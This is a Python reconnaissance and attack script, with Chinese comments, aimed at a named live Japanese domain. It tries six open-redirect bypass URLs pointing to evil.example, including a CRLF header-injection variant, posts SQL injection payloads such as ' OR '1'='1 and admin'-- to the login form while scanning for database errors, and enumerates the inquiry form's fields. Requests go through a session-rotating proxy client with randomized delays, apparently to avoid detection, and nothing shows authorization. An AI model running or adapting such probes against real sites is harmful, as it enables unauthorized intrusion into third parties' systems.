"""测试：(1) NextUrl 开放重定向 (2) 询价表单的存储型注入 (3) 登录 SQLi。

全程只读/最小写入；不提交真实订单，不注册真实账号。
"""
import json
import re
import sys
import time
from urllib.parse import quote, urlencode

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"
OUT = {}


def hidden(html: str) -> dict:
    out = {}
    for m in re.finditer(r'<input[^>]*type="hidden"[^>]*>', html, re.I):
        tag = m.group(0)
        n = re.search(r'name="([^"]*)"', tag)
        v = re.search(r'value="([^"]*)"', tag)
        if n:
            out[n.group(1)] = v.group(1) if v else ""
    return out


c = Client(rotate_every=8, min_gap=0.6, max_gap=1.3)
c.new_session()
c.get(B + "/", fetch_site="none")

# ------------------------------------------------------------ 1 NextUrl
print("## 1. NextUrl 开放重定向")
r = c.get(B + "/Form/Login.aspx", fetch_site="same-origin", referer=B + "/")
# NextUrl 在 VIEWSTATE 里，但也试 query 形式
CAND_URLS = [
    ("abs evil",   "/Form/Login.aspx?nurl=https://evil.example/"),
    ("protorel",   "/Form/Login.aspx?nurl=//evil.example/"),
    ("backslash",  "/Form/Login.aspx?nurl=\\\\evil.example/"),
    ("at-sign",    "/Form/Login.aspx?nurl=https://marutaka-iryo.co.jp@evil.example/"),
    ("dot-crlf",   "/Form/Login.aspx?nurl=/a%0d%0aLocation:https://evil.example/"),
    ("encoded",    "/Form/Login.aspx?nurl=%2f%2fevil.example%2f"),
]
redir = []
for name, path in CAND_URLS:
    try:
        rr = c.get(B + path, fetch_site="same-origin", referer=B + "/")
        ev = "evil.example" in rr.text
        if ev:
            redir.append(name)
        print(f"   {name:11} {rr.status:3} evil_in_page={ev}")
    except Exception as e:
        print(f"   {name:11} EXC {str(e)[:40]}")
OUT["redirect_reflect"] = redir

# ------------------------------------------------------------ 2 登录 SQLi
print("\n## 2. 登录 SQLi（只测错误特征，不爆破）")
r = c.get(B + "/Form/Login.aspx", fetch_site="same-origin", referer=B + "/")
hd = hidden(r.text)
F = {
    "__EVENTTARGET": "",
    "__EVENTARGUMENT": "",
    "__VIEWSTATE": hd.get("__VIEWSTATE", ""),
    "__VIEWSTATEGENERATOR": hd.get("__VIEWSTATEGENERATOR", ""),
    "__EVENTVALIDATION": hd.get("__EVENTVALIDATION", ""),
    "ctl00$ContentPlaceHolder1$tbLoginIdInMailAddr": "",
    "ctl00$ContentPlaceHolder1$tbPassword": "",
    "ctl00$ContentPlaceHolder1$cbAutoCompleteLoginIdFlg": "on",
}
SQL_ERR = re.compile(r"(SQL|SqlException|syntax|OleDb|System\.Data|例外|エラー)", re.I)
PAYLOADS = [
    ("normal", "test@example.com", "x"),
    ("sq", "a'@example.com", "x"),
    ("sq2", "' OR '1'='1", "x"),
    ("sq3", "admin'--", "x"),
    ("dq", 'a"@example.com', "x"),
    ("semi", "a;@example.com", "x"),
]
login_results = []
for name, uid, pw in PAYLOADS:
    f = dict(F)
    f["ctl00$ContentPlaceHolder1$tbLoginIdInMailAddr"] = uid
    f["ctl00$ContentPlaceHolder1$tbPassword"] = pw
    try:
        rr = c.post(B + "/Form/Login.aspx", f,
                    referer=B + "/Form/Login.aspx", fetch_site="same-origin")
        t = rr.text
        err = bool(SQL_ERR.search(t[:12000]))
        # 登录页错误提示常见形态
        msg = re.search(r'(?:id="_ctl\d+_message"|class="[^"]*err[^"]*")[^>]*>([^<]{0,80})',
                        t)
        login_results.append({"payload": name, "status": rr.status,
                              "bytes": len(rr.body), "sqlerr": err,
                              "msg": (msg.group(1).strip() if msg else "")})
        print(f"   {name:7} {rr.status:3} {len(rr.body):>6}B sqlerr={err!s:5} "
              f"{(msg.group(1).strip()[:40] if msg else '')!r}")
    except Exception as e:
        print(f"   {name:7} EXC {str(e)[:50]}")
    time.sleep(0.6)
OUT["login"] = login_results

# ------------------------------------------------------------ 3 询价表单
print("\n## 3. 询价表单字段（只读，不提交）")
r = c.get(B + "/Form/Inquiry/InquiryInput.aspx", fetch_site="same-origin", referer=B + "/")
hd2 = hidden(r.text)
names = re.findall(r'name="(ctl00\$ContentPlaceHolder1\$[^"]*)"', r.text)
print(f"   可控字段 {len(names)} 个:")
for n in sorted(set(names)):
    print("     ", n)
OUT["inquiry_fields"] = sorted(set(names))
OUT["inquiry_hidden"] = list(hd2)

json.dump(OUT, open("/mnt/c/Heisenberg/shield/t07_deep.json", "w", encoding="utf-8"),
          ensure_ascii=False, indent=1)
print(f"\n共 {c.count} 请求 -> shield/t07_deep.json")
